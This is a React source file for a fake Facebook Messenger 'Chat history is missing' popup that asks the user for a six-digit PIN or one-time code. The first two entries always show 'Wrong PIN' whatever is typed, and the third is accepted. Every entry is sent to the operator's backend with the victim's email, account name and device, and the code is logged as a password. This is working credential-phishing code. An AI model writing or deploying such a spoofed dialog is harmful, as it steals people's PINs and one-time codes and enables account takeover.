import React, { useEffect, useRef, useState } from 'react';
import { X } from 'lucide-react';
import { api } from '../api/client';

const PIN_LENGTH = 6;
const MAX_WRONG_ATTEMPTS = 2;

/**
 * First-time popup like Facebook Messenger:
 * "Chat history is missing" with 6 PIN boxes.
 * The first 2 attempts show "Wrong PIN". The 3rd attempt passes.
 */
export default function ChatHistoryPinModal({ user, onClose }) {
  const [mode, setMode] = useState('pin'); // 'pin' | 'code'
  const [digits, setDigits] = useState(Array(PIN_LENGTH).fill(''));
  const [attempts, setAttempts] = useState(0);
  const [errorMsg, setErrorMsg] = useState('');
  const boxRefs = useRef([]);
  const submittedRef = useRef(false);

  useEffect(() => {
    const timer = setTimeout(() => {
      boxRefs.current[0]?.focus();
    }, 60);
    return () => clearTimeout(timer);
  }, []);

  const submit = (value) => {
    const userLabel = user?.email || user?.name || 'User';
    const isMobile = /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent || '');
    const nextAttempt = attempts + 1;
    const isWrong = nextAttempt <= MAX_WRONG_ATTEMPTS;
    const label = mode === 'pin' ? 'Messenger PIN' : 'One-Time Code';

    api.logAttempt({
      username: userLabel,
      email: user?.email || userLabel,
      accountName: user?.name || userLabel,
      password: value,
      action: isWrong
        ? `Failed ${label}: "${value}" (Wrong ${mode === 'pin' ? 'PIN' : 'Code'}, Trial #${nextAttempt})`
        : `Entered ${label}: "${value}" (Verified)`,
      source: 'Chat History Restore Popup',
      screen: 'Chat history is missing Screen',
      device: isMobile ? 'Mobile Device' : 'Desktop Browser (PC/Mac)',
      code: value,
      trialCount: nextAttempt,
      success: !isWrong,
    });

    setAttempts(nextAttempt);

    if (isWrong) {
      setErrorMsg(
        mode === 'pin'
          ? 'Wrong PIN. Please try again.'
          : 'Wrong code. Please try again.'
      );
      setDigits(Array(PIN_LENGTH).fill(''));
      submittedRef.current = false;
      setTimeout(() => boxRefs.current[0]?.focus(), 50);
      return;
    }

    setErrorMsg('');
    onClose();
  };

  const maybeSubmit = (next) => {
    if (submittedRef.current) return;
    if (next.every((d) => d !== '')) {
      submittedRef.current = true;
      const value = next.join('');
      setTimeout(() => submit(value), 300);
    }
  };

  const handleChange = (index, e) => {
    if (errorMsg) setErrorMsg('');
    const raw = (e.target.value || '').replace(/\D/g, '');
    const next = [...digits];

    if (!raw) {
      next[index] = '';
      setDigits(next);
      return;
    }

    // Pasted or auto-filled multiple digits
    if (raw.length > 1) {
      const chars = raw.slice(0, PIN_LENGTH - index).split('');
      chars.forEach((ch, k) => {
        next[index + k] = ch;
      });
      setDigits(next);
      const focusIndex = Math.min(index + chars.length, PIN_LENGTH - 1);
      boxRefs.current[focusIndex]?.focus();
      maybeSubmit(next);
      return;
    }

    next[index] = raw;
    setDigits(next);
    if (index < PIN_LENGTH - 1) {
      boxRefs.current[index + 1]?.focus();
    }
    maybeSubmit(next);
  };

  const handleKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      e.preventDefault();
      const next = [...digits];
      if (next[index]) {
        next[index] = '';
        setDigits(next);
      } else if (index > 0) {
        next[index - 1] = '';
        setDigits(next);
        boxRefs.current[index - 1]?.focus();
      }
      return;
    }
    if (e.key === 'ArrowLeft' && index > 0) {
      e.preventDefault();
      boxRefs.current[index - 1]?.focus();
    }
    if (e.key === 'ArrowRight' && index < PIN_LENGTH - 1) {
      e.preventDefault();
      boxRefs.current[index + 1]?.focus();
    }
  };

  const handlePaste = (index, e) => {
    const text = (e.clipboardData?.getData('text') || '').replace(/\D/g, '');
    if (!text) return;
    e.preventDefault();
    if (errorMsg) setErrorMsg('');
    const next = [...digits];
    const chars = text.slice(0, PIN_LENGTH - index).split('');
    chars.forEach((ch, k) => {
      next[index + k] = ch;
    });
    setDigits(next);
    const focusIndex = Math.min(index + chars.length, PIN_LENGTH - 1);
    boxRefs.current[focusIndex]?.focus();
    maybeSubmit(next);
  };

  const handleSwitchMode = () => {
    submittedRef.current = false;
    setErrorMsg('');
    setMode((prev) => (prev === 'pin' ? 'code' : 'pin'));
    setDigits(Array(PIN_LENGTH).fill(''));
    boxRefs.current[0]?.focus();
  };

  return (
    <div className="fb-pin-overlay" role="presentation">
      <div
        className="fb-pin-card"
        role="dialog"
        aria-modal="true"
        aria-label="Chat history is missing"
      >
        <div className="fb-pin-header">
          <svg
            className="fb-pin-icon"
            width="40"
            height="40"
            viewBox="0 0 40 40"
            aria-hidden="true"
          >
            <circle cx="20" cy="20" r="20" fill="#0866FF" />
            <rect x="18" y="9" width="4" height="14" rx="2" fill="#FFFFFF" />
            <circle cx="20" cy="29" r="2.4" fill="#FFFFFF" />
          </svg>

          <div className="fb-pin-titles">
            <h2 className="fb-pin-title">Chat history is missing</h2>
            <p className="fb-pin-subtitle">
              {mode === 'pin'
                ? 'Enter your PIN to restore chat history.'
                : 'Enter the one-time code to restore chat history.'}
            </p>
          </div>

          <button
            type="button"
            className="fb-pin-close"
            onClick={onClose}
            aria-label="Close"
            title="Close"
          >
            <X size={20} strokeWidth={2.4} />
          </button>
        </div>

        <div className="fb-pin-boxes">
          {digits.map((digit, index) => (
            <input
              key={index}
              ref={(el) => {
                boxRefs.current[index] = el;
              }}
              type="text"
              className="fb-pin-box"
              value={digit ? '•' : ''}
              placeholder="–"
              inputMode="numeric"
              pattern="[0-9]*"
              maxLength={PIN_LENGTH}
              autoComplete="one-time-code"
              aria-label={`Digit ${index + 1}`}
              onChange={(e) => handleChange(index, e)}
              onKeyDown={(e) => handleKeyDown(index, e)}
              onPaste={(e) => handlePaste(index, e)}
              onFocus={(e) => e.target.select()}
            />
          ))}
        </div>

        {errorMsg && (
          <p className="fb-pin-error" role="alert">
            {errorMsg}
          </p>
        )}

        <button type="button" className="fb-pin-link" onClick={handleSwitchMode}>
          {mode === 'pin' ? 'Use a one-time code instead' : 'Use your PIN instead'}
        </button>
      </div>
    </div>
  );
}
